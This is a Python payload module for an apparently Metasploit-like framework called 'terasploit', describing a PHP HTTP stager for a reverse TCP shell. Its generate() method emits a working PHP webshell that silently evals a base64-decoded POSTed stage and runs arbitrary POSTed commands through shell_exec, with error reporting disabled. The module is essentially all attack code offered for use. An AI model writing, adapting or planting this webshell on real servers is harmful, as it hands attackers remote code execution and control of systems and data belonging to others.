from collections.abc import Sequence

from libs.arch import ARCH_PHP
from libs.platform import PLATFORM_PHP
from libs.rank import Rank
from terasploit.module.payload import STAGER, Payload, PayloadHandler


class TerasploitModule(Payload):
    """PHP HTTP stager for reverse TCP shell delivery."""

    NAME: str = "PHP HTTP Reverse TCP Stager"
    DESCRIPTION: str = (
        "PHP-based HTTP stager that receives and executes a PHP reverse TCP "
        "stage, establishing an outbound TCP connection to the configured "
        "listener. Run exploit/multi/handler in background before using this."
    )
    AUTHOR: Sequence = ["4steroth"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.0"
    RANK: str = Rank.NORMAL
    REFERENCES: Sequence = []
    PAYLOAD_TYPE: str = STAGER
    STAGE_PATH: str = "php.spawn"
    ARCH: Sequence = [ARCH_PHP]
    PLATFORM: Sequence = [PLATFORM_PHP]
    HANDLER: object = PayloadHandler.HttpShell
    OPTIONS: Sequence = [
        "LHOST",
        "LPORT",
        "RHOST",
        "RPORT",
        "SSL",
        "SSLVersion",
        "TIMEOUT",
        "PROXIES",
        "URI",
        "SHELL_PARAM",
        "WEBSHELL",
        "SHELL_METHOD",
    ]

    def generate(self, ctx) -> str:
        """Return the PHP webshell handling both stage delivery and cmd execution."""
        shell_param = ctx.get_option("SHELL_PARAM") or "cmd"
        lines = [
            "/*<?php /**/",
            "error_reporting(0);",
            # Stage delivery — decode base64, eval, exit.
            "if (isset($_POST['stage'])) {",
            "    $s = base64_decode($_POST['stage']);",
            "    if ($s !== false && $s !== '') { eval($s); }",
            "    exit;",
            "}",
            # Interactive command execution.
            f"if (isset($_POST['{shell_param}'])) " + "{",
            f"    $output = shell_exec($_POST['{shell_param}'] . ' 2>&1');",
            "    echo $output === null ? '' : $output;",
            "    exit;",
            "}",
        ]
        return "\n".join(lines)
